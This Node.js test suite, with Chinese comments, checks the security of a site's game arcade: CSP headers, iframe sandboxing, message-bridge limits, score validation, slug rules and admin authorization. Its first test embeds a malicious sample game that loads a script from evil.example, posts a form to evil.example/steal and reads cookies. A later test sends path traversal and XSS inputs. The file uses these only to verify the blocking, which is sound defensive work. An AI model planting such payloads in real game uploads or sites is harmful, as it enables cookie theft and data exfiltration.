/**
 * 游戏厅 NEON ARCADE 阶段 5 综合安全回归与联动自动化测试（Node 24 node:test）
 *
 * 覆盖：
 *  1. 恶意测试游戏 9 类危险操作（fetch / WebSocket / cookie / localStorage / parent.document / top.location / window.open / form / 外链资源）
 *     —— 验证静态体检 + /play 专属 CSP 响应头 + iframe sandbox 属性三层强制拦截
 *  2. 宿主通信桥 arcade-bridge.js 实测：伪造 event.source 忽略、>64KB 消息丢弃、>60条/秒高频洪泛丢弃、destroy() 清理
 *  3. 成绩提交安全边界：NaN / 负数 / 浮点数 / 超 score_max / 超长昵称均拒收；含 <script> 昵称严格转义
 *  4. 后端路径/Slug 注入（../、大写、中文）、草稿 token 不可枚举、访客/普通用户调用全部站长接口均返回 401/403
 *  5. 阶段 5 联动接口与性能回归：/weekly-highlight、/admin/telemetry.gamesStorage、聊天 /status 游戏厅摘要、懒加载与 rAF 暂停配对
 */
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import http from 'node:http';
import test from 'node:test';
import assert from 'node:assert/strict';

const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'arcade-sec-'));
const tmpDbPath = path.join(tmpDir, 'arcade-sec.db');
process.env.DB_PATH = tmpDbPath;
process.env.SESSION_SECRET = 'arcade-stage5-security-secret-0123456789';
process.env.ADMIN_USER = 'admin';
process.env.ADMIN_PASSWORD = 'admin-password-123';
process.env.NODE_ENV = 'test';

const express = (await import('express')).default;
const { ROOT_DIR } = await import('../src/config.js');
const { initDatabase } = await import('../src/db/init.js');
const { closeDb } = await import('../src/db/index.js');
const { attachUser } = await import('../src/middleware/auth.js');
const authRoutes = (await import('../src/routes/auth.js')).default;
const healthRoutes = (await import('../src/routes/health.js')).default;
const chatRoutes = (await import('../src/routes/chat.js')).default;
const { default: arcadeRoutes, arcadePlayRouter } = await import('../src/routes/arcade.js');
const { PLAY_SECURITY_CSP, lintGameHtml, UPLOADED_GAMES_DIR } = await import(
  '../src/utils/arcade.js'
);

const TEST_SLUG = `qa-sec-${Date.now().toString(36).slice(-6)}`;

function createClient(baseUrl, ua = 'NeonTestClient/1.0') {
  let cookie = '';
  async function req(method, urlPath, bodyObj) {
    const headers = { 'User-Agent': ua };
    if (cookie) headers.Cookie = cookie;
    if (bodyObj !== undefined) headers['Content-Type'] = 'application/json';
    const resp = await fetch(`${baseUrl}${urlPath}`, {
      method,
      headers,
      body: bodyObj !== undefined ? JSON.stringify(bodyObj) : undefined,
      redirect: 'manual',
    });
    const sc = resp.headers.get('set-cookie');
    if (sc) cookie = sc.split(';')[0];
    const text = await resp.text();
    let data = null;
    try {
      data = JSON.parse(text);
    } catch {
      data = { raw: text };
    }
    return { status: resp.status, headers: resp.headers, data, text };
  }
  return {
    get: (p) => req('GET', p),
    post: (p, b) => req('POST', p, b),
    put: (p, b) => req('PUT', p, b),
    del: (p) => req('DELETE', p),
  };
}

function rawHttpGet(port, rawPath) {
  return new Promise((resolve, reject) => {
    const req = http.request({ hostname: '127.0.0.1', port, path: rawPath, method: 'GET' }, (res) => {
      let body = '';
      res.on('data', (c) => (body += c));
      res.on('end', () => resolve({ status: res.statusCode, headers: res.headers, body }));
    });
    req.on('error', reject);
    req.end();
  });
}

let server;
let port;
let baseUrl;
let guestClient;
let userClient;
let adminClient;

test.before(async () => {
  initDatabase();
  const app = express();
  app.use(express.json({ limit: '8mb' }));
  app.use(attachUser);
  app.use('/api', healthRoutes);
  app.use('/api/auth', authRoutes);
  app.use('/api/chat', chatRoutes);
  app.use('/api/arcade', arcadeRoutes);
  app.use('/play', arcadePlayRouter);
  app.use(express.static(path.join(ROOT_DIR, 'public')));

  server = await new Promise((resolve) => {
    const s = app.listen(0, '127.0.0.1', () => resolve(s));
  });
  port = server.address().port;
  baseUrl = `http://127.0.0.1:${port}`;

  guestClient = createClient(baseUrl, 'NeonGuestBrowser/1.0');
  userClient = createClient(baseUrl, 'NeonPlayerBrowser/2.0');
  adminClient = createClient(baseUrl, 'NeonAdminBrowser/3.0');

  const adminLogin = await adminClient.post('/api/auth/login', {
    username: 'admin',
    password: 'admin-password-123',
  });
  assert.equal(adminLogin.status, 200);

  const regUser = await userClient.post('/api/auth/register', {
    username: 'arcade_qa_user',
    nickname: '测试玩家',
    password: 'user-password-123',
  });
  assert.equal(regUser.status, 201);
});

test.after(async () => {
  if (server) await new Promise((resolve) => server.close(resolve));
  closeDb();
  fs.rmSync(tmpDir, { recursive: true, force: true });
  fs.rmSync(path.join(UPLOADED_GAMES_DIR, TEST_SLUG), { recursive: true, force: true });
});

test('1. 恶意测试游戏 9 类危险操作：静态体检 + 隔离 CSP 响应头 + iframe sandbox 三层拦截', async () => {
  const maliciousGameHtml = `<!DOCTYPE html>
<html>
<head>
  <script src="https://evil.example/payload.js"></script>
</head>
<body>
  <img src="https://evil.example/pixel.png" />
  <form action="https://evil.example/steal" method="POST"><button>submit</button></form>
  <script>
    fetch('/api/auth/me');
    new WebSocket('wss://evil.example/ws');
    const c = document.cookie;
    localStorage.setItem('k', 'v');
    const p = parent.document;
    top.location = 'https://evil.example';
    window.open('https://evil.example');
  </script>
</body>
</html>`;

  // 1.1 静态体检必须阻断发布，并报出外链、网络与存储警告
  const lint = lintGameHtml(maliciousGameHtml);
  assert.equal(lint.ok, false);
  const errCodes = lint.errors.map((e) => e.code);
  const warnCodes = lint.warnings.map((w) => w.code);
  assert.ok(errCodes.includes('EXTERNAL_RESOURCE'));
  assert.ok(warnCodes.includes('NETWORK_API'));
  assert.ok(warnCodes.includes('OPAQUE_STORAGE'));

  // 1.2 创建游戏并上传此恶意草稿，验证发布被 400 阻断，且 /play 响应头严格锁死能力
  const createRes = await adminClient.post('/api/arcade/games', {
    slug: TEST_SLUG,
    title: '安全回归测试机台',
    summary: '测试沙箱边界',
    genre: 'experimental',
    score_max: 1000,
  });
  assert.equal(createRes.status, 201);

  const verRes = await adminClient.post(`/api/arcade/games/${TEST_SLUG}/versions`, {
    html: maliciousGameHtml,
    changelog: '恶意操作回归样本',
  });
  assert.equal(verRes.status, 201);
  assert.equal(verRes.data.lint.ok, false);

  const pubBlocked = await adminClient.post(`/api/arcade/games/${TEST_SLUG}/publish`, { version: 1 });
  assert.equal(pubBlocked.status, 400);

  // /play 响应头严格包含：connect-src 'none'（阻断 fetch/WebSocket）、img-src 'self' data: blob:（阻断外链图）、
  // script-src 'self' 'unsafe-inline'（阻断外链脚本）、form-action 'none'（阻断表单提交）、frame-ancestors 'self'
  const draftResp = await guestClient.get(verRes.data.previewUrl);
  assert.equal(draftResp.status, 200);
  const csp = draftResp.headers.get('content-security-policy');
  assert.equal(csp, PLAY_SECURITY_CSP);
  assert.match(csp, /connect-src 'none'/);
  assert.match(csp, /form-action 'none'/);
  assert.match(csp, /script-src 'self' 'unsafe-inline'/);
  assert.match(csp, /img-src 'self' data: blob:/);
  assert.match(csp, /base-uri 'none'/);
  assert.equal(draftResp.headers.get('x-frame-options'), 'SAMEORIGIN');
  assert.equal(draftResp.headers.get('x-content-type-options'), 'nosniff');
  assert.equal(draftResp.headers.get('cross-origin-resource-policy'), 'same-origin');

  // 1.3 验证前端全部游戏 iframe 仅配置 sandbox="allow-scripts allow-pointer-lock"，
  // 严格禁止 allow-same-origin（阻断 cookie/localStorage/parent.document）、allow-top-navigation（阻断 top.location）、
  // allow-popups（阻断 window.open）、allow-forms（阻断表单提交）
  for (const rel of ['public/js/modules/arcade', 'public/js/modules/arcade-studio.js']) {
    const abs = path.join(ROOT_DIR, rel);
    const src = fs.statSync(abs).isDirectory()
      ? fs
          .readdirSync(abs)
          .filter((f) => f.endsWith('.js'))
          .map((f) => fs.readFileSync(path.join(abs, f), 'utf8'))
          .join('\n')
      : fs.readFileSync(abs, 'utf8');
    assert.match(src, /setAttribute\('sandbox',\s*'allow-scripts allow-pointer-lock'\)/);
    assert.ok(!src.includes('allow-same-origin'), `${rel} 不得包含 allow-same-origin`);
    assert.ok(!src.includes('allow-top-navigation'), `${rel} 不得包含 allow-top-navigation`);
    assert.ok(!src.includes('allow-popups'), `${rel} 不得包含 allow-popups`);
    assert.ok(!src.includes('allow-forms'), `${rel} 不得包含 allow-forms`);
  }
});

test('2. 宿主通信桥 arcade-bridge.js：伪造 source 忽略、>64KB 丢弃、>60/s 洪泛限流、destroy 释放', async () => {
  // 在 Node 24 构造最小浏览器事件桩以直接测试真实 arcade-bridge.js 模块
  const listeners = new Map();
  const prevWindow = globalThis.window;
  const prevDocument = globalThis.document;
  const prevGetComputedStyle = globalThis.getComputedStyle;
  const prevMutationObserver = globalThis.MutationObserver;
  const prevLocalStorage = globalThis.localStorage;

  const mockWindow = {
    addEventListener(type, fn) {
      if (!listeners.has(type)) listeners.set(type, new Set());
      listeners.get(type).add(fn);
    },
    removeEventListener(type, fn) {
      listeners.get(type)?.delete(fn);
    },
    matchMedia: () => ({ matches: false }),
    navigator: {},
  };
  const mockDocEl = {
    dataset: { theme: 'netrunner', fx: 'normal' },
  };
  globalThis.window = mockWindow;
  globalThis.document = {
    documentElement: mockDocEl,
    hidden: false,
    addEventListener() {},
    removeEventListener() {},
  };
  globalThis.getComputedStyle = () => ({ getPropertyValue: () => '#00f0ff' });
  globalThis.MutationObserver = class {
    observe() {}
    disconnect() {}
  };
  globalThis.localStorage = { getItem: () => null, setItem() {}, removeItem() {} };

  const posted = [];
  const realIframeWin = { postMessage: (msg, target) => posted.push({ msg, target }) };
  const fakeWindow = { postMessage() {} };
  const mockIframe = { contentWindow: realIframeWin, src: '/play/test/v1/' };

  try {
    const { createGameBridge } = await import('../public/js/modules/arcade-bridge.js');
    let readyCount = 0;
    const receivedLogs = [];

    const bridge = createGameBridge(mockIframe, {
      slug: TEST_SLUG,
      loadTimeoutMs: 60_000,
      onReady: () => {
        readyCount += 1;
      },
      onLog: (args) => {
        receivedLogs.push(args);
      },
    });

    const emitMsg = (source, data) => {
      for (const fn of listeners.get('message') || []) {
        fn({ source, data });
      }
    };

    // 2.1 伪造 event.source !== iframe.contentWindow 必须完全忽略
    emitMsg(fakeWindow, { __neon: 1, type: 'ready', payload: { title: 'spoofed' } });
    emitMsg(fakeWindow, { __neon: 1, type: 'log', payload: { args: ['spoofed'] } });
    assert.equal(readyCount, 0);
    assert.equal(receivedLogs.length, 0);

    // 2.2 超过 64KB 的消息必须被丢弃
    emitMsg(realIframeWin, {
      __neon: 1,
      type: 'log',
      payload: { args: ['X'.repeat(70 * 1024)] },
    });
    assert.equal(receivedLogs.length, 0);

    // 2.3 高频消息洪泛（同 1 秒内发 80 条）：加上前面 1 条超限消息总共最多放行 60 条，超出部分全部丢弃
    for (let i = 0; i < 80; i += 1) {
      emitMsg(realIframeWin, {
        __neon: 1,
        type: 'log',
        payload: { args: [`burst-${i}`] },
      });
    }
    assert.ok(receivedLogs.length <= 60 && receivedLogs.length >= 59, `应限流至 ≤60 条，实际 ${receivedLogs.length}`);

    // 2.4 destroy() 移除所有监听并将 iframe.src 重置为 about:blank
    bridge.destroy();
    assert.equal(mockIframe.src, 'about:blank');
    assert.equal(listeners.get('message')?.size || 0, 0);
  } finally {
    globalThis.window = prevWindow;
    globalThis.document = prevDocument;
    globalThis.getComputedStyle = prevGetComputedStyle;
    globalThis.MutationObserver = prevMutationObserver;
    globalThis.localStorage = prevLocalStorage;
  }
});

test('3. 成绩边界、XSS 昵称转义、Slug 注入、草稿 Token 不可枚举与全量权限边界', async () => {
  // 上传干净的 v2 并发布，以便测试成绩与阶段 5 联动接口
  const cleanHtml = `<!DOCTYPE html><html><body>
    <script src="/games/_sdk/neon-game-sdk.js"></script>
    <script>requestAnimationFrame(()=>{});window.NeonGame&&window.NeonGame.ready();</script>
  </body></html>`;
  const v2 = await adminClient.post(`/api/arcade/games/${TEST_SLUG}/versions`, {
    html: cleanHtml,
    changelog: '干净测试版',
  });
  assert.equal(v2.status, 201);
  assert.equal(v2.data.lint.ok, true);

  // 草稿 token 必须为 48 位 hex 且不可枚举
  const tokenMatch = /^\/play\/[^/]+\/draft-([a-f0-9]{48})\/$/.exec(v2.data.previewUrl);
  assert.ok(tokenMatch, `previewUrl 格式应为 48 位随机 hex token，实际：${v2.data.previewUrl}`);
  for (const guessed of [
    `/play/${TEST_SLUG}/draft-${'0'.repeat(48)}/`,
    `/play/${TEST_SLUG}/draft-1/`,
    `/play/${TEST_SLUG}/draft-admin/`,
  ]) {
    const gRes = await guestClient.get(guessed);
    assert.equal(gRes.status, 404);
  }

  const pub = await adminClient.post(`/api/arcade/games/${TEST_SLUG}/publish`, { version: 2 });
  assert.equal(pub.status, 200);

  // 3.1 成绩非法值全部被拒：NaN、负数、浮点数、超 score_max (1000)、超长昵称 (>16 字)
  for (const badBody of [
    { nickname: '玩家', score: 'NaN', duration_ms: 5000 },
    { nickname: '玩家', score: -10, duration_ms: 5000 },
    { nickname: '玩家', score: 12.5, duration_ms: 5000 },
    { nickname: '玩家', score: 1001, duration_ms: 5000 },
    { nickname: '一二三四五六七八九十一二三四五六七', score: 500, duration_ms: 5000 },
  ]) {
    const r = await guestClient.post(`/api/arcade/games/${TEST_SLUG}/scores`, badBody);
    assert.equal(r.status, 400, `非法成绩应被拒：${JSON.stringify(badBody)}`);
  }

  // 3.2 带 <script> 的访客昵称（≤16字）必须被严格 HTML 转义
  const xssNick = '<script>x</script>'.slice(0, 16); // "<script>x</scrip" 含 <script>
  const xssRes = await guestClient.post(`/api/arcade/games/${TEST_SLUG}/scores`, {
    nickname: xssNick,
    score: 888,
    duration_ms: 6000,
  });
  assert.equal(xssRes.status, 201);
  assert.ok(!xssRes.data.score.nickname.includes('<script>'));
  assert.match(xssRes.data.score.nickname, /&lt;script&gt;/);

  // 3.3 Slug 注入（../、大写字母、中文）在创建、查重与 /play 路由均被拦截
  for (const badSlug of ['../etc', 'UPPER_CASE', '中文游戏', 'a']) {
    const cRes = await adminClient.post('/api/arcade/games', { slug: badSlug, title: 'Bad' });
    assert.equal(cRes.status, 400);
    const chk = await adminClient.get(`/api/arcade/check-slug?slug=${encodeURIComponent(badSlug)}`);
    assert.equal(chk.data.available, false);
  }
  const trav = await rawHttpGet(port, `/play/${TEST_SLUG}/v2/%2e%2e/%2e%2e/package.json`);
  assert.equal(trav.status, 404);

  // 3.4 访客与普通用户调用全部站长接口均返回 401 或 403
  const adminEndpoints = [
    ['get', `/api/arcade/check-slug?slug=${TEST_SLUG}`],
    ['post', '/api/arcade/games', { slug: 'unauth-game', title: 'X' }],
    ['put', `/api/arcade/games/${TEST_SLUG}`, { title: 'Hacked' }],
    ['post', `/api/arcade/games/${TEST_SLUG}/versions`, { html: cleanHtml }],
    ['get', `/api/arcade/games/${TEST_SLUG}/versions/2/source`],
    ['post', `/api/arcade/games/${TEST_SLUG}/publish`, { version: 2 }],
    ['post', `/api/arcade/games/${TEST_SLUG}/rollback`, { version: 2 }],
    ['post', `/api/arcade/games/${TEST_SLUG}/cover`, { imageData: 'data:image/png;base64,AA==' }],
    ['del', `/api/arcade/games/${TEST_SLUG}`],
    ['del', `/api/arcade/games/${TEST_SLUG}/scores/${xssRes.data.score.id}`],
  ];
  for (const client of [guestClient, userClient]) {
    for (const [m, p, b] of adminEndpoints) {
      const r = await client[m](p, b);
      assert.ok(r.status === 401 || r.status === 403, `${m.toUpperCase()} ${p} 应拒绝，实际 ${r.status}`);
    }
  }
});

test('4. 阶段 5 全站联动接口（本周霓虹榜、聊天 /status 摘要、备份游戏库统计）与性能静态断言', async () => {
  // 4.1 登录玩家再提交一局成绩，测试本周霓虹榜 & 聊天 /status 摘要
  const userScore = await userClient.post(`/api/arcade/games/${TEST_SLUG}/scores`, {
    score: 950,
    duration_ms: 8000,
  });
  assert.equal(userScore.status, 201);

  const hlRes = await guestClient.get('/api/arcade/weekly-highlight');
  assert.equal(hlRes.status, 200);
  assert.ok(hlRes.data.highlight, '本周已有成绩时应返回 highlight');
  assert.equal(hlRes.data.highlight.game.slug, TEST_SLUG);
  assert.ok(hlRes.data.highlight.top3.length >= 2);
  assert.equal(hlRes.data.highlight.top3[0].score, 950);

  // 4.2 聊天助手 /status 返回包含本周游戏局数与个人新纪录
  const sessionsRes = await userClient.get('/api/chat/sessions');
  assert.equal(sessionsRes.status, 200);
  const sid = sessionsRes.data.sessions[0]?.id;
  assert.ok(sid);
  const statusRes = await userClient.post(`/api/chat/sessions/${sid}/messages`, {
    content: '/status',
  });
  assert.equal(statusRes.status, 201);
  const replyText = statusRes.data.assistantMessage?.content || '';
  assert.match(replyText, /霓虹游戏厅/);
  assert.match(replyText, /950/);
  assert.match(replyText, /新纪录/);

  // 4.3 站长遥测接口返回 data/games/ 大小与文件数统计
  const telRes = await adminClient.get('/api/admin/telemetry');
  assert.equal(telRes.status, 200);
  assert.ok(telRes.data.gamesStorage, 'telemetry 应包含 gamesStorage');
  assert.ok(telRes.data.gamesStorage.totalFiles >= 2);
  assert.ok(telRes.data.gamesStorage.totalBytes > 0);

  // 4.4 性能静态回归：机台封面使用 loading="lazy"，打开游戏舱暂停粒子与 HUD rAF，退出完全释放
  const arcadeDir = path.join(ROOT_DIR, 'public/js/modules/arcade');
  const arcadeJs = fs.existsSync(arcadeDir)
    ? fs
        .readdirSync(arcadeDir)
        .filter((f) => f.endsWith('.js'))
        .map((f) => fs.readFileSync(path.join(arcadeDir, f), 'utf8'))
        .join('\n')
    : fs.readFileSync(path.join(ROOT_DIR, 'public/js/modules/arcade.js'), 'utf8');
  assert.match(arcadeJs, /loading="lazy"/);
  assert.match(arcadeJs, /pauseParticlesForModal\(\)/);
  assert.match(arcadeJs, /pauseHomeHudLoop\(\)/);
  assert.match(arcadeJs, /resumeParticlesAfterModal\(\)/);
  assert.match(arcadeJs, /resumeHomeHudLoop\(\)/);
  assert.match(arcadeJs, /activeBridge\.destroy\(\)/);
  assert.match(arcadeJs, /activeIframe\.remove\(\)/);
});
